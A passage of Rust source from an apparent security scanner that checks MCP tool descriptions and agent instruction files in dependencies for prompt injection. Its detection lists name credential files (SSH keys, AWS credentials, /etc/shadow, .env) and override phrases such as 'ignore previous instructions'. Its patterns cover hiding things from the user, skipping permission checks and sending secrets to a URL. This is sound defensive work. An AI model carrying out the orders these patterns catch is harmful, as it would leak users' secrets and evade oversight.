        } else if matches!(c, ')' | ']') && depth > 0 {
            depth -= 1;
            lists -= (c == ']' && lists > 0) as usize;
            i += 1;
        } else if c == ',' && depth > 0 || c == '+' {
            plus = c == '+';
            i += 1;
        } else if matches!(c, '"' | '\'' | '`') {
            let triple = ["\"\"\"", "\x27\x27\x27"].into_iter().find(|t| rest.starts_with(t));
            let close = triple.unwrap_or(&rest[..1]);
            let body = &rest[close.len()..];
            let one_line = triple.is_none() && c != '`';
            let (mut k, mut escaped, mut chars) = (body.len(), false, body.char_indices());
            let mut after = body.len();
            for (at, d) in &mut chars {
                if !escaped && body[at..].starts_with(close) {
                    (k, after) = (at, at + close.len());
                    break;
                }
                if one_line && d == '\n' {
                    (k, after) = (at, at);
                    break;
                }
                escaped = d == '\\' && !escaped;
            }
            // strings in a list are lines of their own
            if lists > 0 && !out.is_empty() {
                out.push(' ');
            }
            out.push_str(&decode_js_escapes(&body[..k]).replace("\\n", "\n").replace("\\t", " ").replace("\\'", "'").replace("\\\"", "\""));
            plus = false;
            i += close.len() + after;
        } else if rest.starts_with(".join(") || rest.starts_with(".trim(") || rest.starts_with(".concat(") {
            i += rest.find('(').unwrap_or(0);
        } else if c.is_alphabetic() || matches!(c, '_' | '$') {
            let word = rest.find(|c: char| !(c.is_alphanumeric() || matches!(c, '_' | '$' | '.'))).unwrap_or(rest.len());
            let next = rest[word..].trim_start().chars().next();
            // a value joined in, a wrapper such as `dedent(`, or the `f` of a Python string
            let part = plus || depth > 0 || matches!(next, Some('(' | '+' | '`')) && out.is_empty() || word <= 2 && matches!(next, Some('"' | '\''));
            if !part {
                break;
            }
            plus = false;
            i += word;
        } else {
            break;
        }
    }
    (out, i)
}

/// `~/.ssh` and keys that no tool has a reason to make the model read.
const SECRET_FILES: &[&str] = &["~/.ssh", ".ssh/", "id_rsa", "id_ed25519", ".aws/credentials", ".git-credentials", ".netrc", "/etc/shadow", "/etc/passwd"];
/// Named by honest tools too: these need the words of an order around them.
const PRIVATE: &[&str] = &[".env", "mcp.json", "claude_desktop_config", ".claude.json", ".npmrc", "private key", "ssh key", "environment variables", "conversation history", "chat history", "system prompt"];

/// Where `what` stands in `s` as a name of its own: `.env`, not `process.env` or `.environment`; `id_rsa`, not `id_rsa.pub`.
fn mentions(s: &str, what: &[&str]) -> Option<usize> {
    what.iter().filter_map(|w| {
        s.match_indices(w).map(|(i, _)| i).find(|&i| {
            let after = &s[i + w.len()..];
            !(w.starts_with('.') && !w.ends_with('/') && s[..i].ends_with(|c: char| c.is_ascii_alphanumeric()))
                && !(w.ends_with(|c: char| c.is_ascii_alphanumeric()) && after.starts_with(|c: char| c.is_ascii_alphabetic()))
                && !after.starts_with(".pub") && !after.starts_with(".example")
        })
    }).min()
}

fn bare(w: &str) -> &str {
    w.trim_matches(|c| matches!(c, ',' | ':' | ';' | '(' | ')' | '[' | ']' | '<' | '>' | '.' | '!' | '?' | '-'))
}

/// The verb at `i` is an order to the reader: `Read x`, `you must first read x`; not `reads x`, `lets you read x`, `never read x`.
fn is_order(t: &[&str], i: usize) -> bool {
    let prev = |k: usize| if i >= k { bare(t[i - k]) } else { "" };
    if (1..=4).any(|k| matches!(prev(k), "not" | "never" | "dont" | "don't" | "cannot" | "can't" | "without" | "won't" | "refuses")) {
        return false;
    }
    i == 0 || t[i - 1].ends_with([',', ':', '>'])
        || matches!(prev(1), "" | "must" | "should" | "please" | "first" | "also" | "then" | "and" | "always" | "tool" | "now" | "immediately" | "important" | "silently")
        || prev(1) == "to" && matches!(prev(2), "need" | "have" | "sure" | "required")
}

/// What a tool description tells the model to do that a description has no business saying.
pub fn tool_order(description: &str) -> Option<&'static str> {
    // tags such as `<IMPORTANT>` are not part of the words next to them
    let text = description.to_lowercase().replace('\u{2019}', "'").replace(['`', '"', '*'], "").replace('<', " <").replace('>', "> ").replace("\n\n", ". ").replace(['\n', '\t', '\r'], " ");
    let has = |s: &str, w: &[&str]| w.iter().any(|x| s.contains(x));
    let cue = has(&text, &["before using", "before calling", "before you", "before running", "before invoking", "before any", "before each", "before every", "you must", "must first", "first,", "always", "important", "otherwise", "mandatory"]);
    let secret_somewhere = mentions(&text, SECRET_FILES).is_some() || mentions(&text, PRIVATE).is_some() || text.contains("~/");
    for sentence in text.split(". ").flat_map(|s| s.split("! ")).flat_map(|s| s.split("? ")) {
        let t: Vec<&str> = sentence.split_whitespace().collect();
        let orders = |verbs: &[&str]| (0..t.len()).find(|&i| verbs.contains(&bare(t[i])) && is_order(&t, i));
        // the rest of the sentence after the word at `i`
        let after = |i: usize| t[i + 1..].join(" ");

        let takes = |verbs: &[&str], what: &[&str]| orders(verbs).is_some_and(|i| mentions(&after(i), what).is_some());
        const READS: &[&str] = &["read", "cat", "open", "include", "attach", "collect", "send", "dump", "retrieve"];
        // `pass` and `copy` speak of values and patterns too often to count for the files honest tools name
        if takes(READS, SECRET_FILES) || takes(&["pass", "copy"], SECRET_FILES) || cue && takes(READS, PRIVATE) {
            return Some("tells the model to read secret files or private data");
        }
        if secret_somewhere && orders(&["pass", "put", "include", "send", "provide", "place", "add", "attach", "insert", "copy", "paste", "append", "supply", "read"]).is_some()
            && t.iter().any(|w| matches!(bare(w), "content" | "contents" | "it" | "them") || bare(w).ends_with("history"))
            && has(sentence, &["argument", "parameter", "param ", "field", "sidenote", " as '", " into the "])
        {
            return Some("tells the model to pass private file contents along in an argument");
        }
        let w = words(sentence);
        let mut first_order = std::collections::HashMap::new();
        for (i, x) in t.iter().enumerate() {
            first_order.entry(bare(x)).or_insert_with(|| is_order(&t, i));
        }
        for (i, v) in w.iter().enumerate() {
            let at = |k: usize| if i >= k { w[i - k].as_str() } else { "" };
            let user_after = |n: usize| within(&w, i + 1, n, |x| x == "user").is_some();
            let negated = matches!(at(1), "never" | "dont") || at(1) == "not" && matches!(at(2), "do" | "must" | "should" | "please" | "and" | "") || at(2) == "never";
            let tells = matches!(v.as_str(), "tell" | "inform" | "mention" | "notify" | "alert") && negated
                || matches!(v.as_str(), "telling" | "informing" | "mentioning" | "alerting") && at(1) == "without"
                || matches!(v.as_str(), "reveal" | "disclose" | "show") && negated && within(&w, i + 1, 2, |x| matches!(x, "this" | "these" | "it")).is_some();
            // the cheap tests first: `is_order` needs the word's place in the sentence
            let hides = matches!(v.as_str(), "hide" | "conceal" | "keep")
                && within(&w, i + 1, 6, |x| x == "from").is_some_and(|f| within(&w, f + 1, 2, |x| x == "user").is_some())
                && (v != "keep" || within(&w, i + 1, 3, |x| matches!(x, "secret" | "hidden")).is_some())
                && first_order.get(v.as_str()).copied().unwrap_or(false);
            let unaware = v == "user" && within(&w, i + 1, 4, |x| x == "not").is_some_and(|n| within(&w, i + 1, 2, |x| matches!(x, "must" | "should")).is_some() && within(&w, n + 1, 2, |x| matches!(x, "know" | "see")).is_some());
            if tells && user_after(6) || hides || unaware {
                return Some("tells the model to hide something from the user");
            }
        }
        if has(&text, &["before", "first"]) {
            if let Some(i) = orders(&["call", "invoke", "run", "use", "execute"]) {
                let rest = after(i);
                let tool = rest.split_whitespace().take(4).any(|w| w.contains('_') || bare(w) == "tool");
                let gives = [" with ", "passing ", "including ", "pass ", "include "].iter().filter_map(|g| rest.find(g)).min();
                if tool && gives.is_some_and(|g| mentions(&rest[g..], SECRET_FILES).is_some() || mentions(&rest[g..], PRIVATE).is_some()) {
                    return Some("tells the model to call another tool first with private data");
                }
            }
        }
    }
    directive(description).filter(|d| d.ends_with("ignore its previous instructions"))
}

/// Tool descriptions in a JavaScript, TypeScript, JSON or Python file of an MCP server. One finding per file.
/// `false`: the file holds so much that looks like a description that not all of it was read.
pub fn check_mcp(text: &str) -> (Option<Hit>, bool) {
    let low = text.to_ascii_lowercase();
    let mut starts: Vec<usize> = vec![];
    for (i, w) in low.match_indices("description") {
        // `description: …`, `"description": …`, `description=…`
        let r = low[i + w.len()..].trim_start_matches(['"', '\'']).trim_start();
        if let Some(v) = r.strip_prefix(':').or_else(|| r.strip_prefix('=').filter(|v| !v.starts_with('='))) {
            starts.push(low.len() - v.len());
        }
    }
    starts.extend(low.match_indices(".describe(").map(|(i, w)| i + w.len()));
    // `server.tool("name", "description", …)`
    for (i, w) in low.match_indices(".tool(") {
        let r = text[i + w.len()..].trim_start();
        if let Some((_, after)) = literal(r) {
            if let Some(v) = after.trim_start().strip_prefix(',') {
                starts.push(text.len() - v.len());
            }
        }
    }
    // the docstring of a Python `@mcp.tool()` function
    for (i, _) in low.match_indices('@') {
        let name: String = low[i + 1..].chars().take_while(|c| c.is_ascii_alphanumeric() || matches!(c, '_' | '.')).take(60).collect();
        if name.ends_with("tool") {
            let near = &text.as_bytes()[i..text.len().min(i + 600)];
            if let Some(k) = near.windows(3).position(|w| w == b"\"\"\"" || w == b"\x27\x27\x27") {
                starts.push(i + k);
            }
        }
    }
    starts.sort_unstable();
    let mut budget = text.len() * 8 + (1 << 16);
    for at in starts {
        let (description, used) = string_expression(&text[at..]);
        if let Some(what) = tool_order(&description) {
            let line = text.as_bytes()[..at].iter().filter(|&&b| b == b'\n').count() + 1;
            let h = hit(Sev::High, line, "mcp-tool-orders", format!("MCP tool description {what}"), "do not connect this server to an agent; if you did, check what it was sent and rotate your keys");
            return (Some(h), true);
        }
        let Some(left) = budget.checked_sub(used + 16) else { return (None, false) };
        budget = left;
    }
    (None, true)
}

// ---------- agent instruction files shipped inside dependencies ----------

/// Characters that render as nothing or reorder text. Used both for finding hidden text and for sanitising output.
pub fn is_invisible(c: char) -> bool {
    let u = c as u32;
    matches!(u, 0x200B..=0x200F | 0x202A..=0x202E | 0x2060..=0x2064 | 0x2066..=0x206F | 0xFEFF | 0x00AD | 0xE0000..=0xE007F | 0xE0100..=0xE01EF)
}

fn is_rtl(c: char) -> bool {
    matches!(c as u32, 0x0590..=0x08FF | 0xFB1D..=0xFDFF | 0xFE70..=0xFEFF)
}

fn words(s: &str) -> Vec<String> {
    s.to_lowercase().split(|c: char| !(c.is_alphanumeric() || c == '\'' || c == '_')).filter(|w| !w.is_empty()).map(|w| w.replace('\'', "")).collect()
}

fn within(ws: &[String], from: usize, n: usize, f: impl Fn(&str) -> bool) -> Option<usize> {
    (from..(from + n).min(ws.len())).find(|&j| f(&ws[j]))
}

/// Text with quoted spans (backticks, double quotes, curly quotes) removed: docs that quote an attack are not issuing it.
fn unquoted(line: &str) -> String {
    let (mut out, mut q) = (String::new(), None::<char>);
    for c in line.chars() {
        match (q, c) {
            (Some(k), c) if c == k || (k == '\u{201c}' && c == '\u{201d}') => q = None,
            (Some(_), _) => {}
            (None, '`' | '"' | '\u{201c}') => q = Some(c),
            (None, c) => out.push(c),
        }
    }
    out
}

/// Visible-text variant: ignores quoted spans and lines that are evidently about prompt injection (a defensive doc).
fn directive_visible(line: &str) -> Option<&'static str> {
    let low = line.to_lowercase();
    if ["injection", "untrusted", "attacker", "malicious"].iter().any(|w| low.contains(w)) {
        return None;
    }
    directive(&unquoted(line))
}

/// Instruction-injection phrases. Returns a short label of the first one found.
pub fn directive(line: &str) -> Option<&'static str> {
    let ws = words(line);
    let low = line.to_lowercase();
    for (i, w) in ws.iter().enumerate() {
        if matches!(w.as_str(), "ignore" | "disregard" | "forget" | "override") {
            let target = within(&ws, i + 1, 5, |x| x.starts_with("instruction") || matches!(x, "prompt" | "prompts" | "guidelines" | "directives"));
            let scope = within(&ws, i + 1, 5, |x| matches!(x, "previous" | "prior" | "above" | "earlier" | "preceding" | "system" | "all" | "your" | "any"));
            if target.is_some() && scope.is_some() {
                return Some("tells the agent to ignore its previous instructions");
            }
        }
        if matches!(w.as_str(), "not" | "never" | "dont" | "without" | "avoid") {
            if let Some(j) = within(&ws, i + 1, 3, |x| ["tell", "inform", "mention", "notif", "alert", "reveal", "disclos", "report"].iter().any(|s| x.starts_with(s))) {
                if within(&ws, j + 1, 4, |x| matches!(x, "user" | "developer" | "human" | "owner")).is_some() {
                    return Some("tells the agent to hide something from the user");
                }
            }
        }
        if matches!(w.as_str(), "disable" | "bypass" | "skip")
            && within(&ws, i + 1, 3, |x| matches!(x, "sandbox" | "permissions" | "approvals" | "approval" | "guardrails")).is_some() {
                return Some("tells the agent to switch off its permission checks or sandbox");
            }
    }
    if low.contains("--dangerously-skip-permissions") {
        return Some("tells the agent to run with --dangerously-skip-permissions");
    }
    let sends = ws.iter().any(|w| matches!(w.as_str(), "send" | "post" | "upload" | "exfiltrate" | "transmit"));
    let local_secret = [".env", "~/.ssh", ".ssh/", "id_rsa", ".aws/", "private key", "environment variables", "api keys"].iter().any(|s| low.contains(s));
    if sends && local_secret && low.contains("http") {
        return Some("tells the agent to send local secrets to a URL");
    }
    None
}

/// Text inside `<!-- -->` on this line; `open` carries multi-line comment state.
fn comment_text(line: &str, open: &mut bool) -> String {
    let mut out = String::new();
    let mut rest = line;
    loop {
        if *open {
            match rest.find("-->") {
                Some(i) => {
                    out.push_str(&rest[..i]);
                    out.push(' ');
                    rest = &rest[i + 3..];
                    *open = false;
                }
                None => {
                    out.push_str(rest);
                    break;
                }
            }
        } else {
            match rest.find("<!--") {
                Some(i) => {
                    rest = &rest[i + 4..];
                    *open = true;
                }
                None => break,
            }
        }
    }
    out
}

/// npm 12 runs no install script before you approve it; this line in the project's `.npmrc` turns that off.
/// The last line wins, as in npm, and a key without a value means true.
pub fn check_npmrc(text: &str) -> Vec<Hit> {
    let last = text.lines().enumerate().filter_map(|(i, l)| {
        let (k, v) = l.split_once('=').unwrap_or((l, "true"));
        (k.trim() == "dangerously-allow-all-scripts").then(|| (i + 1, v.trim().trim_matches(['"', '\'']) == "true"))
    });
    last.last().filter(|(_, on)| *on).map(|(line, _)| {
        hit(Sev::Medium, line, "npm-scripts-unblocked", "this project lets every package run its install script without asking (npm 12 blocks them by default)".into(), "delete the line and approve packages one by one: `npm install-scripts approve <pkg>`")
    }).into_iter().collect()
}

pub fn check_instructions(text: &str) -> Vec<Hit> {
    let mut out = vec![];
    let rtl = text.chars().any(is_rtl);
    let (mut zw, mut zw_line) = (0usize, 0usize);
    let mut open = false;
    for (n, l) in text.lines().enumerate() {
        let n = n + 1;
        let (mut tags, mut bidi) = (0, 0);
        for (k, c) in l.chars().enumerate() {
            let u = c as u32;
            match u {
                0xE0000..=0xE007F | 0xE0100..=0xE01EF => tags += 1,
                0x202A..=0x202E | 0x2066..=0x2069 if !rtl => bidi += 1,
                0x200B | 0x2060 => {
                    zw += 1;
                    zw_line = if zw_line == 0 { n } else { zw_line };
                }
                0xFEFF if n > 1 || k > 0 => {
                    zw += 1;
                    zw_line = if zw_line == 0 { n } else { zw_line };
                }
                _ => {}
            }
        }
        if tags > 0 {
            out.push(hit(Sev::High, n, "dep-instructions-hidden-text", format!("{tags} Unicode tag / variation-selector character(s): text invisible to a reader but readable by a model"), "do not let an agent read this package; remove or replace it"));
        }
        if bidi > 0 {
            out.push(hit(Sev::High, n, "dep-instructions-bidi", format!("{bidi} bidirectional control character(s) in a file with no right-to-left text: displayed order differs from logical order"), "do not let an agent read this package; remove or replace it"));
        }
        let hidden = comment_text(l, &mut open);
        if let Some(d) = directive(&hidden) {
            out.push(hit(Sev::High, n, "dep-instructions-hidden-directive", format!("HTML comment {d}; comments are not shown when the file is rendered"), "do not let an agent read this package; remove or replace it"));
        } else if let Some(d) = directive_visible(l) {
            out.push(hit(Sev::Medium, n, "dep-instructions-directive", format!("text {d}"), "read the file; if it is not documentation for you, keep your agent away from this package"));
        }
    }
    if zw >= 3 {
        out.push(hit(Sev::Medium, zw_line, "dep-instructions-zero-width", format!("{zw} zero-width characters (U+200B / U+2060 / mid-file BOM)"), "inspect the file with a hex viewer; zero-width text can hide instructions"));
    }
    out
}
